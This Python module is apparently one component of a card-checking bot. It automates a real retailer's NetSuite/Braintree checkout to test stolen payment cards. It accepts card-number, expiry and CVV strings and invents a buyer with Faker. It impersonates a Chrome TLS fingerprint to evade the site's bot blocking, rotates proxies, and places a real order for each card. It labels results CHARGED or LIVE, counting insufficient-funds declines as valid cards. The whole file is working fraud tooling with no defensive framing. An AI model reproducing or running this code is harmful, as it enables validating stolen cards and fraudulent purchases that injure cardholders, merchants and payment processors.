"""Braintree (NetSuite / Carbon2Cobalt). Bot interface `process_card`. Price label $9.99."""

import json
import random
import re
import time
from datetime import datetime

import requests
from requests.adapters import HTTPAdapter
from faker import Faker

try:
    from curl_cffi import requests as _cffi_requests
    _HAS_CFFI = True
except ImportError:
    _HAS_CFFI = False

# carbon2cobalt fingerprint-blocks the order-submit POST for plain `requests`
# clients (bare 404, empty body); a Chrome TLS fingerprint is required.
_PROXY_ERRORS = (requests.exceptions.ProxyError,)
_TIMEOUT_ERRORS = (requests.exceptions.Timeout,)
if _HAS_CFFI:
    _PROXY_ERRORS += (_cffi_requests.exceptions.ProxyError,)
    _TIMEOUT_ERRORS += (_cffi_requests.exceptions.Timeout,)

# UA consistent with the curl_cffi Chrome impersonation profile.
_CFFI_CHROME_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"

PRICE_LABEL = "$5"

# A gateway "insufficient funds / do not honor" decline means the card is valid
# but short on money — that is a LIVE hit, not a plain DECLINED. The NetSuite
# submit returns those as errorMessage text rather than a purchase number, so
# they must be classified before the generic DECLINED return.
_LIVE_KEYWORDS = (
    "insufficient funds",
    "insufficient_funds",
    "no available payment information",
    "do not honor",
    "do not honour",
)

# (connect, read) per HTTP call — many sequential steps; keep connect low, read enough for proxy + site.
_TIMEOUT_DEFAULT = (5, 32)
# Tokenize (Braintree) and final submit can be slower than catalog/checkout calls.
_TIMEOUT_GATEWAY = (7, 55)


def _configure_session(session: requests.Session) -> None:
    """HTTP keep-alive pool; no auto-retries (faster fail, no double charges)."""
    adapter = HTTPAdapter(pool_connections=10, pool_maxsize=20, max_retries=0)
    session.mount("https://", adapter)
    session.mount("http://", adapter)


def _new_session(proxy_dict: dict | None):
    """Chrome-fingerprinted session (curl_cffi) with requests fallback."""
    if _HAS_CFFI:
        return _cffi_requests.Session(impersonate="chrome", proxies=proxy_dict or None)
    session = requests.Session()
    _configure_session(session)
    if proxy_dict:
        session.proxies.update(proxy_dict)
    return session


def _http(
    session: requests.Session,
    method: str,
    url: str,
    *,
    timeout: tuple[int, int] | float | None = None,
    **kwargs,
):
    to = _TIMEOUT_DEFAULT if timeout is None else timeout
    return session.request(method, url, timeout=to, **kwargs)


class _GateError(Exception):
    """Raised when a gate HTTP step gets a non-JSON or error response."""

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
]


def _elapsed(t0: float) -> str:
    return f"{int((time.time() - t0) * 1000)}ms"


def _format_decline_error(err: str) -> str:
    """Shorten e.g. 'GATEWAY_REJECTED : null : Unavailable Gateway Rejection Reason:FRAUD'
    to 'Gateway Rejection Reason:FRAUD'."""
    if not err or not isinstance(err, str):
        return err
    m = re.search(r"Gateway Rejection Reason:\s*(.+?)\s*$", err, flags=re.I | re.S)
    if m:
        return f"Gateway Rejection Reason:{m.group(1).strip()}"
    return err


def _result(status: str, response: str, price: str, t0: float) -> dict:
    return {"status": status, "response": response, "price": price, "time": _elapsed(t0)}


def _check_step(resp: requests.Response, step: str, ok: tuple[int, ...] = (200,)) -> None:
    """Fail fast with a readable step label instead of a cascading KeyError.

    The NetSuite endpoints are JSON services; a non-200 here would otherwise
    surface much later as a confusing KeyError deep in the flow.
    """
    if resp.status_code not in ok:
        raise _GateError(f"{step} HTTP_{resp.status_code}")


def _payment_code_for_cc(cc: str) -> str:
    if cc.startswith("4"):
        return "5"
    if cc.startswith(("5", "2")):
        return "4"
    if cc.startswith("6"):
        return "6"
    if cc.startswith("3"):
        return "3"
    return "5"


def _card_error_verdict(result, t0: float) -> dict | None:
    """Turn a NetSuite error payload into a card verdict, or None when there is none.

    Both the tokenise (PaymentMethod) and the submit (LiveOrder) steps answer a
    refused card with an `errorMessage` instead of a record — indexing
    `result['internalid']` there would raise a bare KeyError and hide the
    gateway's reason behind an opaque, retryable ERROR.
    """
    if not isinstance(result, dict):
        return None
    err = result.get("errorMessage")
    if err is None and isinstance(result.get("error"), str):
        err = result.get("error")
    if err is None:
        return None
    if isinstance(err, dict):
        err = json.dumps(err)[:220]
    else:
        err = _format_decline_error(str(err))
    err_txt = str(err)[:500]
    # Insufficient funds / do-not-honor means the card is valid but short on
    # money — that is a LIVE hit, not a plain decline.
    if any(kw in err_txt.lower() for kw in _LIVE_KEYWORDS):
        return _result("LIVE", err_txt, PRICE_LABEL, t0)
    return _result("DECLINED", err_txt, PRICE_LABEL, t0)


PAYMENT_KEYS = {
    "5": "5,5,1555641112",
    "4": "4,5,1555641112",
    "6": "6,5,1555641112",
    "3": "3,5,1555641112",
}


def process_card(card_str: str, proxy_dict: dict | None = None) -> dict:
    """Carbon2Cobalt checkout check."""
    t0 = time.time()
    parts = [p.strip() for p in card_str.strip().split("|")]
    if len(parts) != 4:
        return _result("ERROR", "INVALID_CARD_FORMAT", "N/A", t0)
    cc, mm, yy, ccv = parts
    if not (cc.isdigit() and mm.isdigit() and yy.isdigit() and ccv.isdigit()):
        return _result("ERROR", "INVALID_CARD_FORMAT", "N/A", t0)

    mm = str(int(mm))
    yy = "20" + yy if len(yy) == 2 else yy
    cc_internal_id = _payment_code_for_cc(cc)

    try:
        fake = Faker('en_US')
        first_name = fake.first_name()
        last_name = fake.last_name()
        address_1 = fake.street_address()
        city = fake.city()
        state = 'NY'
        ny_postcodes = [
            "11210", "11211", "11212", "11213", "11214", "11215", "11216", "11217", "11218",
            "11219", "11220", "11221", "11222", "11223", "11224", "11225", "11226", "11228",
            "11229", "11230", "11231", "11232", "11233", "11234", "11235", "11236", "11237",
            "11238", "11239", "11354", "11355", "11356", "11357", "11358", "11360", "11361",
            "11362", "11363", "11364", "11365", "11366", "11367", "11368", "11369", "11370",
            "11372", "11373", "11374", "11375", "11377", "11378", "11379", "11385", "11411",
            "11412", "11413", "11414", "11415", "11416", "11417", "11418", "11419", "11420",
            "11421", "11422", "11423", "11426", "11427", "11428", "11429", "11430", "11432",
            "11433", "11434", "11435", "11436", "11691", "11692", "11693", "11694", "11697"
        ]

        postcode = random.choice(ny_postcodes)
        email = fake.email(domain='gmail.com')
        area_code = fake.random_element(elements=('212', '347', '646', '718', '917', '929'))
        phone = fake.numerify(text=f'{area_code}#######')
        name = f"{first_name} {last_name}"
        session_time = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        user_agent = _CFFI_CHROME_UA if _HAS_CFFI else random.choice(UA_POOL)

        session = _new_session(proxy_dict)

        timestamp = str(int(time.time() * 1000))


        #=== STEP 1 ===
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'upgrade-insecure-requests': '1',
            'user-agent': user_agent,
        }

        # Product page HTML is large; stream + first chunk only — cookies arrive in headers.
        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/Effortlessly-Cool-Mens-Accessories-Sling-Shot-199033",
            headers=headers,
            stream=True,
        )
        try:
            next(response.iter_content(chunk_size=65536), None)
        finally:
            response.close()
        _check_step(response, "PRODUCT_PAGE")

        #=== STEP 2 ===
        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'shopping',
            'user-agent': user_agent,
        }

        params = {
            'c': '4687809',
            'n': '2',
        }

        json_data = [
            {
                'item': {
                    'internalid': 8641,
                    'type': 'InvtPart',
                },
                'quantity': 1,
                'options': [],
                'location': '',
                'fulfillmentChoice': 'ship',
                'freeGift': False,
            },
        ]

        response = _http(
            session,
            "POST",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Line.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        try:
            response_json = response.json()
            line_internal_id = response_json['lines'][0]['internalid']
        except:
            line_internal_id = f"item6813set{int(time.time() * 1000)}"
        _check_step(response, "LINE_ADD")


        #=== STEP 3 ===
        headers = {
            'priority': 'u=0, i',
            'upgrade-insecure-requests': '1',
            'user-agent': user_agent,
        }

        params = {
            'is': 'checkout',
        }

        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/checkout.ssp",
            params=params,
            headers=headers,
        )
        _check_step(response, "CHECKOUT_SSP")

        timestamp = str(int(time.time() * 1000))

        #=== STEP 4 ===
        headers = {
            'priority': 'u=1',
            'user-agent': user_agent,
        }

        params = {
            'X-SC-Touchpoint': 'checkout',
            't': timestamp,
        }

        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/checkout.environment.shortcache.ssp",
            params=params,
            headers=headers,
        )
        _check_step(response, "ENV_SHORTCACHE")

        timestamp = str(int(time.time() * 1000))

        #=== STEP 5 ===
        headers = {
            'priority': 'u=1',
            'user-agent': user_agent,
        }

        params = {
            't': timestamp,
        }

        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/customFieldsMetadata.ssp",
            params=params,
            headers=headers,
        )
        _check_step(response, "CUSTOM_FIELDS")
        timestamp = str(int(time.time() * 1000))

        #=== STEP 6 ===
        headers = {
            'priority': 'u=1, i',
            'user-agent': user_agent,
        }

        params = {
            'lang': 'en_US',
            'cur': 'USD',
            'X-SC-Touchpoint': 'checkout',
            't': timestamp,
        }

        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/CheckoutEnvironment.Service.ss",
            params=params,
            headers=headers,
        )
        _check_step(response, "CHECKOUT_ENV")

        timestamp = str(int(time.time() * 1000))

        #=== STEP 7 ===
        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            'internalid': 'cart',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        response = _http(
            session,
            "GET",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
        )
        _check_step(response, "CART_FETCH_1")

        #=== STEP 8 ===
        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'firstname': first_name,
            'lastname': last_name,
            'email': email,
        }

        response = _http(
            session,
            "POST",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/Account.RegisterAsGuest.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        _check_step(response, "GUEST_REGISTER")
        #=== STEP 9 ===

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            'internalid': 'cart',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'addresses': [
                {
                    'internalid': f'US-NY--{postcode}----null',
                    'country': 'US',
                    'state': 'NY',
                    'zip': postcode,
                },
            ],
            'shipmethods': [],
            'lines': [
                {
                    'item': {
                        'internalid': 8641,
                        'type': 'InvtPart',
                    },
                    'quantity': 1,
                    'internalid': line_internal_id,
                    'options': [],
                    'location': '',
                    'fulfillmentChoice': 'ship',
                    'freeGift': False,
                },
            ],
            'paymentmethods': [],
            'internalid': 'cart',
            'confirmation': {
                'addresses': [],
                'shipmethods': [],
                'lines': [],
                'paymentmethods': [],
            },
            'multishipmethods': [],
            'lines_sort': [line_internal_id],
            'latest_addition': line_internal_id,
            'promocodes': [],
            'ismultishipto': False,
            'shipmethod': '14055',
            'billaddress': '-------null',
            'shipaddress': f'US-NY--{postcode}----null',
            'isPaypalComplete': False,
            'agreetermcondition': False,
            'summary': {},
            'options': {},
            'purchasenumber': '',
            'tempshipaddress': None,
            'isEstimating': True,
        }

        response = _http(
            session,
            "PUT",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        _check_step(response, "CART_SET_ADDR1")

        #=== STEP 10 ===
        timestamp = str(int(time.time() * 1000))

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            'internalid': 'cart',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'addresses': [
                {
                    'zip': postcode,
                    'country': 'US',
                    'company': None,
                    'internalid': f'US---{postcode}----null',
                },
            ],
            'shipmethods': [],
            'lines': [
                {
                    'item': {
                        'internalid': 8641,
                        'type': 'InvtPart',
                    },
                    'quantity': 1,
                    'internalid': line_internal_id,
                    'options': [],
                    'location': '',
                    'fulfillmentChoice': 'ship',
                    'freeGift': False,
                },
            ],
            'paymentmethods': [],
            'internalid': 'cart',
            'confirmation': {
                'addresses': [],
                'shipmethods': [],
                'lines': [],
                'paymentmethods': [],
            },
            'multishipmethods': [],
            'lines_sort': [line_internal_id],
            'latest_addition': line_internal_id,
            'promocodes': [],
            'ismultishipto': False,
            'shipmethod': '14055',
            'billaddress': '-------null',
            'shipaddress': f'US---{postcode}----null',
            'isPaypalComplete': False,
            'agreetermcondition': False,
            'summary': {},
            'options': {},
            'purchasenumber': '',
            'tempshipaddress': {
                'fullname': name,
                'addr1': address_1,
                'addr2': '',
                'city': 'New York',
                'country': 'US',
                'state': 'NY',
                'zip': postcode,
                'phone': phone,
                'isresidential': 'F',
            },
            'isEstimating': True,
        }

        response = _http(
            session,
            "PUT",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        _check_step(response, "CART_SET_ADDR2")

        #=== STEP 11 ===
        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'fullname': name,
            'country': 'US',
            'addr1': address_1,
            'addr2': '',
            'city': 'New York',
            'state': 'NY',
            'zip': postcode,
            'phone': phone,
            'isresidential': 'F',
        }

        response = _http(
            session,
            "POST",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/Address.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        try:
            result = response.json()
        except Exception:
            raise _GateError(f"Address API HTTP_{response.status_code}")
        _check_step(response, "ADDRESS_CREATE")
        address_id = result.get('internalid') if isinstance(result, dict) else None
        if not address_id:
            raise _GateError(f"ADDRESS_CREATE_NO_ID: {json.dumps(result)[:180]}")

        #=== STEP 12 ===
        timestamp = str(int(time.time() * 1000))

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            'internalid': 'cart',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'addresses': [
                {
                    'zip': postcode,
                    'country': 'US',
                    'company': None,
                    'internalid': f'US---{postcode}----null',
                },
            ],
            'shipmethods': [],
            'lines': [
                {
                    'item': {
                        'internalid': 8641,
                        'type': 'InvtPart',
                    },
                    'quantity': 1,
                    'internalid': line_internal_id,
                    'options': [],
                    'location': '',
                    'fulfillmentChoice': 'ship',
                    'freeGift': False,
                },
            ],
            'paymentmethods': [],
            'internalid': 'cart',
            'confirmation': {
                'addresses': [],
                'shipmethods': [],
                'lines': [],
                'paymentmethods': [],
            },
            'multishipmethods': [],
            'lines_sort': [line_internal_id],
            'latest_addition': line_internal_id,
            'promocodes': [],
            'ismultishipto': False,
            'shipmethod': '14055',
            'billaddress': '-------null',
            'shipaddress': address_id,
            'isPaypalComplete': False,
            'agreetermcondition': False,
            'summary': {},
            'options': {},
            'purchasenumber': '',
            'sameAs': False,
            'tempshipaddress': None,
            'isEstimating': False,
        }

        response = _http(
            session,
            "PUT",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        _check_step(response, "CART_SET_VALUE")

        #=== STEP 13 ===

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'ccname': name,
            'hasSecurityCode': True,
            'expmonth': mm,
            'expyear': yy,
            'ccnumber': cc,
            'paymentmethod': PAYMENT_KEYS[cc_internal_id],
            'ccsecuritycode': ccv,
        }

        response = _http(
            session,
            "POST",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/PaymentMethod.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
            timeout=_TIMEOUT_GATEWAY,
        )
        try:
            result = response.json()
        except Exception:
            raise _GateError(f"PaymentMethod API HTTP_{response.status_code}")
        _check_step(response, "PAYMENT_METHOD", ok=(200, 201))
        if not isinstance(result, dict) or not result.get("internalid") or not result.get("paymentmethod"):
            verdict = _card_error_verdict(result, t0)
            if verdict:
                return verdict
            raise _GateError(f"PAYMENT_METHOD_NO_RESULT: {json.dumps(result)[:180]}")
        payment_internal_id = result['internalid']
        pm_internalid = result['paymentmethod']['internalid']
        iscardholderauthenticated = result['paymentmethod']['iscardholderauthenticationsupported']
        creditcardtoken = result['paymentmethod']['creditcardtoken']
        isexternal = result['paymentmethod']['isexternal']
        merchantid = result['paymentmethod']['merchantid']
        cname = result['paymentmethod']['name']
        imagesrc = result['paymentmethod']['imagesrc']
        ispaypal = result['paymentmethod']['ispaypal']
        creditcard = result['paymentmethod']['creditcard']
        key = result['paymentmethod']['key']
        isautomatedclearinghouse = result['paymentmethod']['isautomatedclearinghouse']
        instrumenttypeValue = result.get("instrumenttypeValue", "")
        mask = result['mask']
        ccdefault = result['ccdefault']
        cardexpirationdate = result['cardexpirationdate']
        expyear = result['expyear']
        expmonth = result['expmonth']
        ccname_result = result['ccname']
        cardlastfourdigits = result['cardlastfourdigits']
        cardbrand = result['cardbrand']
        ccsecuritycode_result = result['ccsecuritycode']

        #=== STEP 14 ===
        timestamp = str(int(time.time() * 1000))

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            'internalid': 'cart',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'addresses': [
                {
                    'zip': postcode,
                    'country': 'US',
                    'addr2': '',
                    'addr1': address_1,
                    'city': 'New York',
                    'addr3': '',
                    'isvalid': 'T',
                    'internalid': address_id,
                    'phone': phone,
                    'defaultbilling': 'F',
                    'defaultshipping': 'T',
                    'isresidential': 'F',
                    'state': 'NY',
                    'fullname': name,
                    'company': None,
                },
            ],
            'shipmethods': [],
            'lines': [
                {
                    'item': {
                        'internalid': 8641,
                        'type': 'InvtPart',
                    },
                    'quantity': 1,
                    'internalid': line_internal_id,
                    'options': [],
                    'location': '',
                    'fulfillmentChoice': 'ship',
                    'freeGift': False,
                },
            ],
            'paymentmethods': [
                {
                    'type': 'creditcard',
                    'creditcard': {
                        'internalid': payment_internal_id,
                        'paymentmethod': {
                            'internalid': pm_internalid,
                            'iscardholderauthenticationsupported': iscardholderauthenticated,
                            'creditcardtoken': creditcardtoken,
                            'isexternal': isexternal,
                            'merchantid': merchantid,
                            'name': cname,
                            'imagesrc': imagesrc,
                            'ispaypal': ispaypal,
                            'creditcard': creditcard,
                            'key': key,
                            'isautomatedclearinghouse': isautomatedclearinghouse,
                        },
                        'instrumenttypeValue': instrumenttypeValue,
                        'recordType': 'PaymentCard',
                        'mask': mask,
                        'ccdefault': ccdefault,
                        'cardexpirationdate': cardexpirationdate,
                        'expyear': expyear,
                        'expmonth': expmonth,
                        'ccname': ccname_result,
                        'cardlastfourdigits': cardlastfourdigits,
                        'cardbrand': cardbrand,
                        'ccsecuritycode': ccv,
                    },
                    'primary': True,
                },
            ],
            'internalid': 'cart',
            'confirmation': {
                'addresses': [],
                'shipmethods': [],
                'lines': [],
                'paymentmethods': [],
            },
            'multishipmethods': [],
            'lines_sort': [line_internal_id],
            'latest_addition': line_internal_id,
            'promocodes': [],
            'ismultishipto': False,
            'shipmethod': '14055',
            'billaddress': address_id,
            'shipaddress': address_id,
            'isPaypalComplete': False,
            'agreetermcondition': False,
            'summary': {},
            'options': {},
            'purchasenumber': '',
            'sameAs': True,
            'tempshipaddress': None,
            'isEstimating': False,
        }

        response = _http(
            session,
            "PUT",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
        )
        _check_step(response, "CART_ADD_PAYMENT")

        #=== STEP 15 ===
        timestamp = str(int(time.time() * 1000))

        headers = {
            'priority': 'u=1, i',
            'x-requested-with': 'XMLHttpRequest',
            'x-sc-touchpoint': 'checkout',
            'user-agent': user_agent,
        }

        params = {
            'cur': '1',
            't': timestamp,
            'c': '4687809',
            'n': '2',
        }

        json_data = {
            'addresses': [
                {
                    'zip': postcode,
                    'country': 'US',
                    'addr2': '',
                    'addr1': address_1,
                    'city': 'New York',
                    'addr3': '',
                    'isvalid': 'T',
                    'internalid': address_id,
                    'phone': phone,
                    'defaultbilling': 'T',
                    'defaultshipping': 'T',
                    'isresidential': 'F',
                    'state': 'NY',
                    'fullname': name,
                    'company': None,
                },
            ],
            'shipmethods': [],
            'lines': [
                {
                    'item': {
                        'internalid': 8641,
                        'type': 'InvtPart',
                    },
                    'quantity': 1,
                    'internalid': line_internal_id,
                    'options': [],
                    'location': '',
                    'fulfillmentChoice': 'ship',
                    'freeGift': False,
                },
            ],
            'paymentmethods': [
                {
                    'type': 'creditcard',
                    'primary': True,
                    'creditcard': {
                        'internalid': payment_internal_id,
                        'ccnumber': '************' + cc[-4:],
                        'ccname': name,
                        'ccexpiredate': f'{mm}/{yy}',
                        'ccsecuritycode': ccv,
                        'expmonth': mm,
                        'expyear': yy,
                        'paymentmethod': {
                            'internalid': pm_internalid,
                            'name': cname,
                            'creditcard': True,
                            'ispaypal': False,
                            'isexternal': False,
                            'key': key,
                            'iscardholderauthenticationsupported': iscardholderauthenticated,
                        },
                    },
                },
            ],
            'internalid': None,
            'confirmation': {
                'addresses': [],
                'shipmethods': [],
                'lines': [],
                'paymentmethods': [],
            },
            'multishipmethods': [],
            'lines_sort': [line_internal_id],
            'latest_addition': line_internal_id,
            'promocodes': [],
            'ismultishipto': False,
            'shipmethod': '14055',
            'billaddress': address_id,
            'shipaddress': address_id,
            'isPaypalComplete': False,
            'agreetermcondition': True,
            'summary': {},
            'options': {},
            'purchasenumber': '',
            'sameAs': True,
            'tempshipaddress': None,
            'isEstimating': False,
        }

        response = _http(
            session,
            "POST",
            "https://www.carbon2cobalt.com/sca-dev-2023-1-0/services/LiveOrder.Service.ss",
            params=params,
            headers=headers,
            json=json_data,
            timeout=_TIMEOUT_GATEWAY,
        )
        try:
            result = response.json()
        except Exception:
            raise _GateError(f"Submit API HTTP_{response.status_code}")

        if isinstance(result, dict) and isinstance(result.get("confirmation"), dict) \
                and result["confirmation"].get("purchasenumber"):
            order_number = result["confirmation"]["purchasenumber"]
            return _result("CHARGED", f"ORDER {order_number}", PRICE_LABEL, t0)
        verdict = _card_error_verdict(result, t0)
        if verdict:
            return verdict
        # No purchase number and no error payload: the response shape changed.
        # An unrecognized payload is not a card verdict — do not fake a DECLINE.
        return _result("ERROR", "SUBMIT_NO_RESULT", "N/A", t0)

    except _PROXY_ERRORS:
        return _result("ERROR", "PROXY_DEAD", "N/A", t0)
    except _TIMEOUT_ERRORS:
        return _result("ERROR", "TIMEOUT", "N/A", t0)
    except _GateError as e:
        # A failed HTTP step (bad status, missing field) is a gate/infra error,
        # not a card verdict — otherwise any site-side change makes every card
        # report DECLINED.
        return _result("ERROR", str(e)[:220], "N/A", t0)
    except Exception as e:
        # curl_cffi reports a dead proxy as CurlError(COULDNT_CONNECT), not ProxyError.
        if proxy_dict and _HAS_CFFI and isinstance(e, _cffi_requests.exceptions.CurlError):
            if getattr(e, "code", None) == _cffi_requests.exceptions.CurlECode.COULDNT_CONNECT:
                return _result("ERROR", "PROXY_DEAD", "N/A", t0)
        return _result("ERROR", str(e)[:220], "N/A", t0)


# ── Bot-facing API ───────────────────────────────────────────────────────────
# Mirrors the gate contract main.py expects: run_check / classify / should_retry.

# CHARGED = order placed.  LIVE = the gateway accepted the card and refused it for
# funds/do-not-honor — a valid card, so it counts as a hit for the bot as well.
HIT_STATUSES = ("CHARGED", "LIVE")


def parse_proxy(proxy):
    """Accept a URL, 'host:port', 'host:port:user:pass', 'user:pass@host:port' or an
    existing dict; return a proxies map for the session (curl_cffi or requests)."""
    if not proxy:
        return None
    if isinstance(proxy, dict):
        return proxy
    p = str(proxy).strip()
    if '://' not in p:
        if '@' in p:
            p = 'http://' + p
        else:
            parts = p.split(':')
            if len(parts) == 4:
                host, port, user, pw = parts
                p = f'http://{user}:{pw}@{host}:{port}'
            else:
                p = 'http://' + p
    return {'http': p, 'https': p}


def classify(result) -> str:
    """Map a process_card() result to 'approved' | 'declined' (bot contract)."""
    status = result.get('status', '') if isinstance(result, dict) else ''
    return 'approved' if status in HIT_STATUSES else 'declined'


def should_retry(result) -> bool:
    """True only for engine/infra failures. CHARGED, LIVE and DECLINED are final
    gateway answers — retrying them just replays the same request."""
    status = result.get('status', '') if isinstance(result, dict) else ''
    return status not in HIT_STATUSES + ('DECLINED',)


def run_check(card_str: str, proxy_url: str | None = None) -> dict:
    """Sync bot entrypoint: one card, one proxy URL."""
    return process_card(card_str, parse_proxy(proxy_url))
